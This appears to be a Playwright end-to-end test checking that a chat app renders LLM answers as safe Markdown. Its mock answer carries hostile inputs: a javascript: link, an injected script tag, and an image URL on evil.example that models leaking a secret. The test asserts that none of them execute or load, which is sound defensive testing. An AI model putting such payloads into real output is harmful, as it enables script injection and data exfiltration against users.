import { expect, test } from "@playwright/test";
import { adminApiClient } from "../../admin/e2e/fixtures/adminApi";
import { pointModelAtMockLlm } from "../../admin/e2e/fixtures/mockLlm";
import { loginAsDevAdmin, waitForChatReady } from "./fixtures/login";
import { getMockModelId } from "./fixtures/mockModel";
import { type SeededPersona, seedPersonaForDevAdmin } from "./fixtures/seedPersonas";
import { sendMessage } from "./fixtures/sendMessage";

/**
 * An answer is drawn as Markdown with CollHive's own styles, end to
 * end in the employee web app on the shared mock LLM: a heading, a table and a
 * link become real elements; the link opens in a new tab with the guarded rel
 * and names its host; raw HTML shows as literal text; an image never loads;
 * the employee's own message stays as typed; a reload draws the same answer.
 */
test.describe("formatted answers", () => {
  test("heading, table and a guarded link; raw HTML and images stay inert", async ({ page }) => {
    const client = adminApiClient();
    const mockLlm = await pointModelAtMockLlm(client, ["supervisor"]);
    let seeded: SeededPersona | undefined;
    const suffix = `${Date.now()}-${Math.random().toString(36).slice(2, 8)}`;
    const answer = [
      `## Q3 summary ${suffix}`,
      "",
      "| Region | Revenue |",
      "|:--|--:|",
      "| EMEA | 120 |",
      "| APAC | 95 |",
      "",
      "Read [the full report](https://example.com/q3) or [click](javascript:alert(1)).",
      "",
      "<script>window.__pwned = 1</script>",
      "",
      "![tracking pixel](https://evil.example/p.png?d=secret)",
      "",
      "- one",
      "  - nested",
      "- two",
      "",
      "1. first",
      "2. second",
    ].join("\n");

    const imageRequests: string[] = [];
    page.on("request", (r) => {
      if (r.url().startsWith("https://evil.example")) imageRequests.push(r.url());
    });

    try {
      const mockModelId = await getMockModelId(client);
      await loginAsDevAdmin(page);
      await client.deleteAllConversations().catch(() => {});
      seeded = await seedPersonaForDevAdmin(client, mockModelId, { label: "md" });

      await page.goto("/");
      await waitForChatReady(page);

      mockLlm.script([{ type: "text", content: answer, chunkSize: 24 }]);
      const composer = page.getByPlaceholder("Message…");
      await sendMessage(page, composer, "Give me a **report**.");

      const bubble = page.getByTestId("assistant-bubble");
      await expect(bubble.getByRole("heading", { name: `Q3 summary ${suffix}` })).toBeVisible({
        timeout: 20000,
      });
      // A table, with header cells, drawn as a table.
      const table = bubble.getByRole("table");
      await expect(table).toBeVisible();
      await expect(table.getByRole("columnheader")).toHaveText(["Region", "Revenue"]);
      await expect(table.getByRole("cell", { name: "EMEA" })).toBeVisible();

      // The link: new tab, guarded rel, hover title, and its host after the text.
      const link = bubble.getByRole("link", { name: "the full report" });
      await expect(link).toHaveAttribute("href", "https://example.com/q3");
      await expect(link).toHaveAttribute("target", "_blank");
      await expect(link).toHaveAttribute("rel", /noopener/);
      await expect(link).toHaveAttribute("rel", /noreferrer/);
      await expect(link).toHaveAttribute("rel", /nofollow/);
      await expect(link).toHaveAttribute("title", "https://example.com/q3");
      await expect(bubble).toContainText("the full report (example.com)");

      // javascript: is plain text, never a link.
      await expect(bubble.getByRole("link")).toHaveCount(1);
      await expect(bubble).toContainText("click");

      // Raw HTML shows literally and runs nothing; the image is its alt text, never fetched.
      await expect(bubble).toContainText("<script>window.__pwned = 1</script>");
      expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBe(
        undefined
      );
      await expect(bubble.locator("script, img")).toHaveCount(0);
      await expect(bubble).toContainText("tracking pixel");
      expect(imageRequests).toEqual([]);

      // Tailwind's preflight removes list markers; the Markdown styles restore them.
      const listStyle = (sel: string) =>
        bubble
          .locator(sel)
          .first()
          .evaluate((el) => getComputedStyle(el).listStyleType);
      expect(await listStyle("ul")).toBe("disc");
      expect(await listStyle("ul ul")).toBe("circle");
      expect(await listStyle("ol")).toBe("decimal");

      // The employee's own message stays as they typed it.
      await expect(page.getByText("Give me a **report**.")).toBeVisible();

      // A reload draws the stored answer the same way.
      await page.reload();
      await waitForChatReady(page);
      const reloaded = page.getByTestId("assistant-bubble");
      await expect(reloaded.getByRole("table")).toBeVisible({ timeout: 15000 });
      await expect(reloaded.getByRole("link", { name: "the full report" })).toHaveAttribute(
        "target",
        "_blank"
      );
    } finally {
      await client.deleteAllConversations().catch(() => {});
      await seeded?.cleanup();
      await mockLlm.restore();
    }
  });
});
